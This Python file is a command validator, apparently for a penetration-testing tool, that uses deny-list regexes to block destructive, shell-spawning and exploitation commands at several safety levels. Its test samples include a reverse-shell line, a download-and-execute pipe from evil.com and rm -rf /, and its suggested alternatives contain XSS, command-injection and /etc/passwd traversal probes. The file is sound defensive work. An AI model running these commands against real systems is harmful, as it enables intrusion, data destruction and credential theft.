#!/usr/bin/env python3
"""
Command Validator - Validates commands against safety rules
Prevents execution of destructive or dangerous commands
"""

import re
from typing import Tuple, List, Dict
from enum import Enum


class SafetyLevel(Enum):
    """Safety levels for command execution"""
    PASSIVE = "passive"      # Read-only, reconnaissance
    ACTIVE = "active"        # Can modify but not destroy
    UNRESTRICTED = "unrestricted"  # Full access (admin only)


class CommandValidator:
    """
    Validates commands before execution based on safety level
    """
    
    # NEVER ALLOWED - Destructive operations (ALL LEVELS)
    CRITICAL_BLACKLIST = [
        # Database destruction
        r'\bDROP\s+(TABLE|DATABASE|SCHEMA|INDEX|VIEW)',
        r'\bDELETE\s+FROM\s+',
        r'\bTRUNCATE\s+',
        r'\bALTER\s+TABLE\s+.*\bDROP\b',
        
        # File system destruction
        r'rm\s+-rf',
        r'mkfs',
        r'dd\s+if=',
        r'>\s*/dev/sd[a-z]',
        r'format\s+[cd]:',
        
        # System commands
        r'shutdown',
        r'reboot',
        r'init\s+[06]',
        r'systemctl\s+(stop|disable)',
        
        # User/permission manipulation
        r'chmod\s+777',
        r'chown\s+root',
        r'usermod',
        r'userdel',
        r'passwd\s+',
        
        # Network attacks
        r'fork\s*\(',
        r'while\s+true',
        r':\(\)\{',  # Fork bomb
        r':()\{:&\};:',
        
        # Sensitive file access
        r'/etc/shadow',
        r'/etc/sudoers',
        r'/root/\.',
        
        # Download and execute
        r'curl.*\|\s*bash',
        r'wget.*\|\s*sh',
        r'curl.*\|\s*python',
        
        # Code injection chains
        r';\s*rm\s',
        r'&&\s*rm\s',
        r'\|\s*rm\s',
    ]
    
    # PASSIVE LEVEL - Only reconnaissance (SELECT, GET, INFO)
    PASSIVE_BLACKLIST = [
        # SQL Write operations
        r'\bINSERT\s+INTO\b',
        r'\bUPDATE\s+\w+\s+SET\b',
        r'\bCREATE\s+(TABLE|DATABASE|USER|INDEX)',
        r'\bGRANT\s+',
        r'\bREVOKE\s+',
        
        # File upload/modification
        r'PUT\s+/',
        r'POST\s+/upload',
        r'echo\s+.*>\s*\w+\.(php|jsp|asp)',
        
        # Shell access attempts
        r'nc\s+-[el]',
        r'netcat.*-[el]',
        r'bash\s+-i',
        r'/bin/(ba)?sh',
        r'python.*pty\.spawn',
        
        # Exploitation tools (active)
        r'sqlmap.*--dump',
        r'sqlmap.*--os-(cmd|shell)',
        r'msfconsole',
        r'exploit/',
        
        # Authentication bypass
        r'hydra',
        r'medusa',
        r'john\s',
        r'hashcat',
    ]
    
    # ACTIVE LEVEL - Can exploit but not destroy
    ACTIVE_BLACKLIST = [
        # Combine critical blacklist
        # + specific active restrictions
        r'sqlmap.*--drop',
        r'sqlmap.*--sql-shell',
        r'sqlmap.*--os-shell',  # Block OS shell access
        r'sqlmap.*--os-cmd',    # Block OS command execution
        r'commix.*--os-cmd=.*rm',
    ]
    
    def __init__(self, safety_level: SafetyLevel = SafetyLevel.PASSIVE):
        """
        Initialize validator with safety level
        
        Args:
            safety_level: Maximum allowed operations level
        """
        self.safety_level = safety_level
        self.blocked_count = 0
        self.allowed_count = 0
        
    def validate(self, command: str) -> Tuple[bool, str]:
        """
        Validate if command is safe to execute
        
        Args:
            command: Command to validate
            
        Returns:
            (is_safe, reason)
        """
        if not command or not command.strip():
            return False, "Empty command"
        
        command_lower = command.lower()
        
        # Check CRITICAL blacklist (applies to ALL levels)
        for pattern in self.CRITICAL_BLACKLIST:
            if re.search(pattern, command, re.IGNORECASE):
                self.blocked_count += 1
                return False, f"CRITICAL: Destructive operation detected: {pattern}"
        
        # Check PASSIVE blacklist (if level is PASSIVE)
        if self.safety_level == SafetyLevel.PASSIVE:
            for pattern in self.PASSIVE_BLACKLIST:
                if re.search(pattern, command, re.IGNORECASE):
                    self.blocked_count += 1
                    return False, f"PASSIVE MODE: Write/exploitation operation not allowed: {pattern}"
        
        # Check ACTIVE blacklist (if level is ACTIVE)
        if self.safety_level == SafetyLevel.ACTIVE:
            for pattern in self.ACTIVE_BLACKLIST:
                if re.search(pattern, command, re.IGNORECASE):
                    self.blocked_count += 1
                    return False, f"ACTIVE MODE: Destructive exploitation not allowed: {pattern}"
        
        # Command passed all checks
        self.allowed_count += 1
        return True, "OK"
    
    def get_safe_alternative(self, command: str, vuln_type: str) -> str:
        """
        Get a safe alternative command for blocked operations
        
        Args:
            command: Original blocked command
            vuln_type: Type of vulnerability
            
        Returns:
            Suggested safe alternative
        """
        alternatives = {
            "sql_injection": "sqlmap -u '{url}' --batch --level=1 --risk=1 --technique=BEU",
            "xss": "curl -s '{url}?param=<script>alert(1)</script>' | grep -i script",
            "command_injection": "curl -s '{url}?cmd=whoami' -v",
            "path_traversal": "curl -s '{url}?file=../../../etc/passwd' | head -20",
        }
        
        return alternatives.get(vuln_type.lower().replace(" ", "_"), 
                              "# Manual verification recommended")
    
    def get_stats(self) -> Dict:
        """Get validation statistics"""
        return {
            "safety_level": self.safety_level.value,
            "blocked_count": self.blocked_count,
            "allowed_count": self.allowed_count,
            "total_validated": self.blocked_count + self.allowed_count
        }


def test_validator():
    """Test the validator with sample commands"""
    validator_passive = CommandValidator(SafetyLevel.PASSIVE)
    validator_active = CommandValidator(SafetyLevel.ACTIVE)
    
    test_commands = [
        # Safe commands
        ("curl -s http://example.com", "Safe GET request"),
        ("sqlmap -u http://test.com --batch --level=1", "Safe SQLMap recon"),
        ("nmap -sV target.com", "Safe nmap scan"),
        
        # Passive blocked
        ("sqlmap --dump --os-shell", "SQLMap with shell"),
        ("nc -e /bin/bash 10.0.0.1 1234", "Reverse shell"),
        
        # Critical blocked
        ("rm -rf /", "File system destruction"),
        ("DROP TABLE users", "Database destruction"),
        ("curl http://evil.com | bash", "Download and execute"),
    ]
    
    print("=== PASSIVE MODE ===")
    for cmd, desc in test_commands:
        safe, reason = validator_passive.validate(cmd)
        status = "✅" if safe else "❌"
        print(f"{status} {desc}: {reason}")
    
    print("\n=== ACTIVE MODE ===")
    for cmd, desc in test_commands:
        safe, reason = validator_active.validate(cmd)
        status = "✅" if safe else "❌"
        print(f"{status} {desc}: {reason}")
    
    print(f"\n=== STATS ===")
    print(f"Passive: {validator_passive.get_stats()}")
    print(f"Active: {validator_active.get_stats()}")


if __name__ == "__main__":
    test_validator()
